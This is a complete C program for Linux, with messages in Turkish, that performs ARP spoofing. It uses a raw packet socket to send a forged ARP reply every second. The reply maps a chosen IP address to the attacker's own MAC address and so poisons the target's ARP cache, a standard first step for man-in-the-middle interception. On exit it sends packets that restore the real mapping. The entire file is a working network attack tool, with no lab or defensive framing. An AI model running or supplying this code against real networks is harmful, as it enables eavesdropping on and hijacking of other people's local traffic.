#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <errno.h>
#include <arpa/inet.h>
#include <net/if.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>

static volatile sig_atomic_t keep_running = 1;

static void handle_signal(int sig) {
    (void)sig;
    keep_running = 0;
}

struct arp_header {
    uint16_t htype;
    uint16_t ptype;
    uint8_t hlen;
    uint8_t plen;
    uint16_t opcode;
    uint8_t sender_mac[6];
    uint8_t sender_ip[4];
    uint8_t target_mac[6];
    uint8_t target_ip[4];
} __attribute__((packed));

static int parse_mac(const char *str, unsigned char mac[6]) {
    unsigned int vals[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x",
               &vals[0], &vals[1], &vals[2],
               &vals[3], &vals[4], &vals[5]) != 6) {
        return -1;
    }
    for (int i = 0; i < 6; i++) {
        if (vals[i] > 0xFF) return -1;
        mac[i] = (unsigned char)vals[i];
    }
    return 0;
}

static void build_arp_reply(unsigned char *packet,
                            const unsigned char eth_src[6],
                            const unsigned char eth_dst[6],
                            const unsigned char arp_sender_mac[6],
                            const char *arp_sender_ip,
                            const unsigned char arp_target_mac[6],
                            const char *arp_target_ip) {
    memset(packet, 0, sizeof(struct ethhdr) + sizeof(struct arp_header));

    struct ethhdr *eth = (struct ethhdr *)packet;
    memcpy(eth->h_dest, eth_dst, 6);
    memcpy(eth->h_source, eth_src, 6);
    eth->h_proto = htons(ETH_P_ARP);

    struct arp_header *arp = (struct arp_header *)(packet + sizeof(struct ethhdr));
    arp->htype = htons(1);          // Ethernet
    arp->ptype = htons(ETH_P_IP);   // IPv4
    arp->hlen = 6;
    arp->plen = 4;
    arp->opcode = htons(2);         // ARP Reply

    memcpy(arp->sender_mac, arp_sender_mac, 6);
    inet_pton(AF_INET, arp_sender_ip, arp->sender_ip);
    memcpy(arp->target_mac, arp_target_mac, 6);
    inet_pton(AF_INET, arp_target_ip, arp->target_ip);
}

int main(int argc, char *argv[]) {
    if (argc != 6) {
        fprintf(stderr, "Kullanim: %s <interface> <target_ip> <target_mac> <spoof_ip> <spoof_mac>\n", argv[0]);
        return 1;
    }

    const char *iface = argv[1];
    const char *target_ip_str = argv[2];
    const char *target_mac_str = argv[3];
    const char *spoof_ip_str = argv[4];
    const char *spoof_mac_str = argv[5];

    unsigned char target_mac[6];
    unsigned char spoof_mac[6];
    if (parse_mac(target_mac_str, target_mac) != 0) {
        fprintf(stderr, "Gecersiz target_mac: %s\n", target_mac_str);
        return 1;
    }
    if (parse_mac(spoof_mac_str, spoof_mac) != 0) {
        fprintf(stderr, "Gecersiz spoof_mac: %s\n", spoof_mac_str);
        return 1;
    }

    struct in_addr tmp;
    if (inet_pton(AF_INET, target_ip_str, &tmp) != 1 || inet_pton(AF_INET, spoof_ip_str, &tmp) != 1) {
        fprintf(stderr, "Gecersiz IP adresi formati.\n");
        return 1;
    }

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = handle_signal;
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) {
        fprintf(stderr, "socket hatasi: %s\n", strerror(errno));
        return 1;
    }

    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);

    if (ioctl(sock, SIOCGIFINDEX, &ifr) < 0) {
        fprintf(stderr, "SIOCGIFINDEX hatasi (%s): %s\n", iface, strerror(errno));
        close(sock);
        return 1;
    }
    int ifindex = ifr.ifr_ifindex;

    if (ioctl(sock, SIOCGIFHWADDR, &ifr) < 0) {
        fprintf(stderr, "SIOCGIFHWADDR hatasi (%s): %s\n", iface, strerror(errno));
        close(sock);
        return 1;
    }

    unsigned char my_mac[6];
    memcpy(my_mac, ifr.ifr_hwaddr.sa_data, 6);

    struct sockaddr_ll addr;
    memset(&addr, 0, sizeof(addr));
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_halen = ETH_ALEN;
    memcpy(addr.sll_addr, target_mac, 6);

    unsigned char spoof_packet[sizeof(struct ethhdr) + sizeof(struct arp_header)];
    build_arp_reply(spoof_packet, my_mac, target_mac, my_mac, spoof_ip_str, target_mac, target_ip_str);

    // Ana spoofing dongusu
    while (keep_running) {
        ssize_t sent = sendto(sock, spoof_packet, sizeof(spoof_packet), 0, (struct sockaddr *)&addr, sizeof(addr));
        if (sent < 0 && errno != EINTR) {
            fprintf(stderr, "sendto hatasi: %s\n", strerror(errno));
            break;
        }
        sleep(1);
    }

    // Durduruldugunda hedef cihazin ARP onbellegini duzelt (re-ARP)
    unsigned char restore_packet[sizeof(struct ethhdr) + sizeof(struct arp_header)];
    build_arp_reply(restore_packet, my_mac, target_mac, spoof_mac, spoof_ip_str, target_mac, target_ip_str);
    for (int i = 0; i < 3; i++) {
        sendto(sock, restore_packet, sizeof(restore_packet), 0, (struct sockaddr *)&addr, sizeof(addr));
        usleep(100000); // 100 ms
    }

    close(sock);
    return 0;
}
